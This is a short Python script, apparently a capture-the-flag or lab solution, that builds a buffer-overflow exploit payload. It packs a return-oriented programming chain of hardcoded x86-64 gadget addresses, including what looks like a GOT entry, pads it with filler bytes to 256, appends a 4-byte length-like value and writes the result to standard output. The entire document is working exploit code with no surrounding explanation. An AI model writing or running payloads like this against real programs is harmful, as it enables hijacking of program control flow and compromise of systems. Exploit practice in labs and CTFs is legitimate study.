#!/usr/bin/env python3
import sys

def p64(value):
    return value.to_bytes(8, byteorder="little")

rop = [
    0x40189a,
    0,
    1,
    0x602028,
    0x4018c8,
    0x41,
    0,
    0x401880,
    0,
    0,
    0,
    0,
    0,
    0,
    0,
    0x4018b0,
]

payload = b"".join(p64(x) for x in rop)
payload += b"B" * (256 - len(payload))
payload += p64(200)[:4]

sys.stdout.buffer.write(payload)